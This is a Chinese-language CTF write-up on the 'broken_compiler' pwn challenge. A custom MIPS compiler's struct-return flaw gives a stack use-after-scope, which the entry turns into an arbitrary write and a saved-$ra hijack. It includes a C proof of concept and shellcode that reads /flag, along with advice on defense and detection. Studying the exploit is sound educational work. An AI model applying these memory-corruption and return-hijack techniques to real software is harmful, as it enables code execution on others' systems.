---
id: ctf-pwn-custom-compiler-struct-return-stack-uaf-arbitrary-write-ra-hijack
title: 自制编译器 struct 返回值用单寄存器传局部变量指针：stack use-after-scope 改写栈上指针变量实现任意写，barrier() 强制回写寄存器后劫持 $ra（SPIM/MIPS）
type: scenario
domain: ctf
path: ctf/pwn
technique: compiler-struct-return-stack-use-after-scope-arbitrary-write
tags:
- mips
- spim
- compiler
- use-after-scope
- arbitrary-write
- return-oriented
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T16:09:40+08:00'
  notes: 已对照原文 Pwn/broken_compiler 节核对：$2 传 struct 局部地址的 stack use-after-scope、barrier 空函数强制 dirty 寄存器回写/失效、栈布局 bad._8=ptr(victim)/bad._12=saved $ra、0x00400f00 shellcode 与 $ra 劫持、incomplete struct 越界与 stack clash 注记均与原文代码一致。
url: /docs/ctf/pwn/ctf-pwn-custom-compiler-struct-return-stack-uaf-arbitrary-write-ra-hijack/
draft: false
kb_aliases:
- broken_compiler
- struct 返回值栈 use-after-scope
- 编译器任意地址写
- barrier 强制寄存器回写
- $ra 栈上劫持
---

## 一句话结论

CTF 给出一个把 C 子集编译为 MIPS 汇编、由 SPIM 运行的自制编译器：调用约定用单个寄存器 `$2` 传递返回值，返回 `struct` 时直接把“该 struct 变量的栈地址”放进 `$2`——返回局部 struct 即 stack use-after-scope；struct 在栈上的表示是“一个指针变量 + 分配的空间”，于是通过按值传入的 struct 参数（与返回的 struct 共享调用者栈帧布局）可以改写那个指针变量，把 struct 字段写引向任意地址；配合插入空函数 `barrier()` 强制朴素寄存器分配器把所有 dirty 寄存器回写并失效，可稳定对任意地址写 4 字节，进而改写非叶函数栈上保存的 `$ra`，跳转到预先写在 text 段的 shellcode（SPIM syscall 13/14/15 做 open/read/write 读 flag）。

## 原理

- **返回值传递缺陷**：编译器调用约定“用 `$2` 传返回值”；返回 struct 时把对应变量地址存入 `$2`。若返回的是局部变量，函数返回后其栈帧失效，但地址仍被使用——stack use-after-scope。
- **struct 栈布局**：编译器先在栈上分配“指向 struct 的指针变量”，再分配 struct 空间并把 `$sp` 写入指针变量；字段访问走这个指针。若指针变量被改写，后续字段写即变成任意地址写。
- **改写指针变量**：调用 `overwrite(struct bad mystk)` 时，按值传入的 struct 参数在 callee 栈帧中与 `victim` 指针变量的布局相邻（文章给出栈布局：`bad._8` 正对 `ptr(victim)`、`bad._12` 正对 saved `$ra`）。`mystk._8 = 0x00400f00` 即把 `victim` 指针改为目标地址。
- **barrier() 的作用**：朴素寄存器分配会把最近使用的变量放寄存器；直接改指针变量后，字段写仍走寄存器中的旧指针。插入空函数 `barrier()`：函数调用时所有 dirty 寄存器回写、所有寄存器失效，之后字段访问必须从栈重新加载被劫持的指针，写入才落到目标地址。
- **劫持 $ra**：非叶函数在栈上保存 `$ra`；`mystk._12 = 0x00400f00` 改写保存的 `$ra`，函数返回即跳到 0x00400f00（text 段），执行预先用任意写布局的 MIPS shellcode。
- **第二漏洞**：允许 incomplete struct 类型作为 struct 字段，声明时大小分配错误，后续 `victim.overflow.overflow.x` 形成越界读写。另有循环内定义 struct 重复分配且不探测 guard page 的 stack clash（指令多、易撞沙箱 CPU 时限，非预期解）。

## 触发条件

- 目标程序使用该自定义编译器，且能提交任意 C 子集源码（在线编译挑战）。
- 返回值类型为 struct 的局部变量（触发 use-after-scope），或有 incomplete struct 字段。
- 攻击者能按编译器栈布局安排按值 struct 参数与受害指针变量的相邻关系，并调用空函数强制寄存器回写。
- SPIM 环境允许运行 MIPS shellcode（syscall 13/14/15 可用）。

## 利用步骤

1. 用 `spim -dump` 把 shellcode（open("/flag")/read/write 或 exit）汇编为机器码，确定 text 段中的落点（如 0x00400f00）。
2. 构造 `struct bad {int _0,_4,_8,_12;}` 与 `struct bad stack_uaf(){ struct bad local; return local; }`，让返回的局部 struct 地址落在 `overwrite()` 帧内与 `victim` 指针相邻处。
3. 在 `overwrite(struct bad mystk)` 中：`barrier()` 后 `mystk._8 = shellcode 地址`（改 victim 指针）、`mystk._12 = shellcode 地址`（改 saved `$ra`）。
4. `victim._0.._12 = <MIPS 机器码>` 逐 4 字节写入 text 段；每次改写目标地址后调用 `barrier()` 再写下一组。
5. `main(){ overwrite(stack_uaf()); }`，返回时 `$ra` 被劫持，执行 shellcode 输出 flag。

## PoC

```c
struct bad { int _0; int _4; int _8; int _12; };
struct bad stack_uaf(){ struct bad local; return local; }   // stack use-after-scope
int overwrite(struct bad mystk){
    struct bad victim;
    barrier();                 // 强制回写/失效寄存器
    mystk._12 = 0x00400f00;    // 劫持栈上 saved $ra
    mystk._8  = 0x00400f00;    // 改写栈上 victim 指针
    victim._0 = 0x3c01616c;    // 向 0x00400f00 布局 shellcode
    victim._4 = 0x3423662f;
    victim._8 = 0x34050067;
    victim._12 = 0xafa30000;
    mystk._8 = 0x00400f10; barrier();
    victim._0 = 0xafa50004; /* ... 后续块同上，箭头指向 0x00400f20/30/40 ... */
    return 0;
}
int main(){ overwrite(stack_uaf()); return 0; }
```

MIPS shellcode（SPIM syscall）：`li $v0,13; open("/flag")` → `li $v0,14; read` → `li $v0,15; write(1)` → `li $v0,10; exit`。

## 变体与关联

- 变体：incomplete struct 字段大小分配错误造成直接越界读写（无需 UAF 链）。
- 变体：stack clash（循环内 struct 重复分配、无 guard page 探测）可覆盖代码段，但指令数多、受沙箱时限约束。
- 泛化：任何“按值传递 struct/返回局部聚合地址”的自定义 ABI 都可能有 use-after-scope；寄存器分配器的回写/失效点（空函数调用）是让栈改写生效的关键技巧。
- 边界：原文为 CTF 题（confidence medium），栈布局需按具体编译器实测校准；SPIM 仅为题目环境。

## 检测与防御

- 编译器：返回值 struct 必须由调用者提供目标地址（sret 隐式参数），禁止把被调函数局部地址写入 `$2`；incomplete 类型字段应在语义分析期拒绝；struct 分配前探测栈保护页。
- 防护：开启 canary/影子栈类机制（本题环境无）；对在线编译服务限制可执行输出并隔离模拟器。
- 检测：编译输出中存在“返回后仍使用局部地址”的模式；SPIM 运行日志中异常 text 段写入与 `$ra` 跳转。
